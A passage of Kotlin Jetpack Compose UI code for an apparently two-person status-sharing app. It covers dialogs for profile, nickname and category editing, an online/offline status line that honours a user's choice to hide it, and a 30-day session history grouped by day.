        NickDialog("", title = "New category", onDismiss = { newCat = false }) { Repo.addCat(it); newCat = false }
    }
}

@Composable
fun ProfileDialog(title: String, hasPhoto: Boolean, onDismiss: () -> Unit, onPhoto: () -> Unit, onRemovePhoto: () -> Unit, onNick: () -> Unit) {
    AlertDialog(
        onDismissRequest = onDismiss,
        title = { Text(title) },
        text = {
            Column {
                TextButton(onClick = onPhoto) { Text("🖼 Change photo") }
                if (hasPhoto) TextButton(onClick = onRemovePhoto) { Text("🗑 Remove photo") }
                TextButton(onClick = onNick) { Text("✏️ Change nickname") }
            }
        },
        confirmButton = { TextButton(onClick = onDismiss) { Text("Close") } },
    )
}

@OptIn(ExperimentalLayoutApi::class)
@Composable
fun CatSection(
    c: Cat, current: String, editing: Boolean, first: Boolean, last: Boolean,
    onCustom: () -> Unit, onEditItem: (Item) -> Unit, onEditCat: () -> Unit, onPick: (String) -> Unit,
) {
    val pencil: (@Composable () -> Unit)? = if (editing) { { Text("✏️", fontSize = 12.sp) } } else null
    Row(verticalAlignment = Alignment.CenterVertically) {
        Text(c.name, fontWeight = FontWeight.Bold, modifier = Modifier.weight(1f))
        if (editing) {
            TextButton(onClick = { Repo.moveCat(c.id, -1) }, enabled = !first) { Text("↑") }
            TextButton(onClick = { Repo.moveCat(c.id, 1) }, enabled = !last) { Text("↓") }
            TextButton(onClick = onEditCat) { Text("✏️") }
        }
    }
    FlowRow(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
        c.items.forEach { o ->
            FilterChip(
                selected = !editing && current == o.text,
                onClick = { if (editing) onEditItem(o) else onPick(if (current == o.text) "" else o.text) },
                label = { Text(o.text) },
                trailingIcon = pencil,
            )
        }
        if (!editing && current.isNotBlank() && c.items.none { it.text == current }) {
            FilterChip(selected = true, onClick = { onPick("") }, label = { Text(current) })
        }
        if (!editing) FilterChip(selected = false, onClick = onCustom, label = { Text("+ Custom") })
    }
}

@Composable
fun NickDialog(current: String, title: String = "Nickname (both of you see it)", onDismiss: () -> Unit, onSave: (String) -> Unit) {
    var text by remember { mutableStateOf(current) }
    AlertDialog(
        onDismissRequest = onDismiss,
        title = { Text(title) },
        text = { OutlinedTextField(text, { text = it }, singleLine = true) },
        confirmButton = { TextButton(onClick = { onSave(text) }) { Text("Save") } },
        dismissButton = { TextButton(onClick = onDismiss) { Text("Cancel") } },
    )
}

/** Big status word, plus the smaller line under it. */
fun status(p: Person, now: Long): Pair<String, String> {
    val (online, since, lastSeen) = p.state(now)
    return when {
        !p.visible -> "Hidden" to "Turned off their online status"
        p.hidden(now) -> "Hidden" to "Turned off their active status · back on at ${java.text.SimpleDateFormat("h:mm a", java.util.Locale.getDefault()).format(java.util.Date(p.hiddenUntil()))}"
        online -> "Online" to "for ${dur(now - since)}"
        lastSeen == 0L -> "Offline" to ""
        else -> "Offline" to "Last online ${ago(now - lastSeen)} · was on for ${dur(lastSeen - since)}"
    }
}

/** Last 30 days of someone's online sessions, grouped by day. */
@Composable
fun HistoryDialog(p: Person, title: String, onDismiss: () -> Unit) {
    var list by remember(p.uid) { mutableStateOf<List<Session>?>(null) }
    LaunchedEffect(p.uid) { Repo.loadHistory(p.uid) { list = it } }
    val now = Repo.now()
    val day = remember { java.text.SimpleDateFormat("EEE d MMM", java.util.Locale.getDefault()) }
    val time = remember { java.text.SimpleDateFormat("h:mm a", java.util.Locale.getDefault()) }
    AlertDialog(
        onDismissRequest = onDismiss,
        title = { Text("$title · last 30 days") },
        text = {
            val l = list
            when {
                l == null -> Text("Loading…")
                l.isEmpty() -> Text("Nothing saved yet.")
                else -> Column(Modifier.heightIn(max = 460.dp).verticalScroll(rememberScrollState())) {
                    l.groupBy { day.format(java.util.Date(it.start)) }.forEach { (d, items) ->
                        val total = items.sumOf { (if (it.end == 0L) now else it.end) - it.start }
                        Text("$d · ${dur(total)} total", fontWeight = FontWeight.Bold, modifier = Modifier.padding(top = 10.dp, bottom = 4.dp))
                        items.forEach { sesh ->
                            val end = if (sesh.end == 0L) "now" else time.format(java.util.Date(sesh.end))
                            val len = dur((if (sesh.end == 0L) now else sesh.end) - sesh.start)
                            Text("${time.format(java.util.Date(sesh.start))} – $end   ($len)", fontSize = 14.sp)
                        }
                    }
                }
            }
        },
        confirmButton = { TextButton(onClick = onDismiss) { Text("Close") } },
    )
}

private fun dur(ms: Long): String {
    val s = (ms / 1000).coerceAtLeast(0)
    return when {
        s < 60 -> "${s}s"
        s < 3600 -> "${s / 60}m ${s % 60}s"
        else -> "${s / 3600}h ${s % 3600 / 60}m"
    }
}

private fun ago(ms: Long): String {
    val s = (ms / 1000).coerceAtLeast(0)
    return when {
        s < 10 -> "just now"
        s < 60 -> "${s}s ago"
        s < 3600 -> "${s / 60} min ago"
        s < 86400 -> "${s / 3600} h ago"
        else -> "${s / 86400} d ago"
    }
}
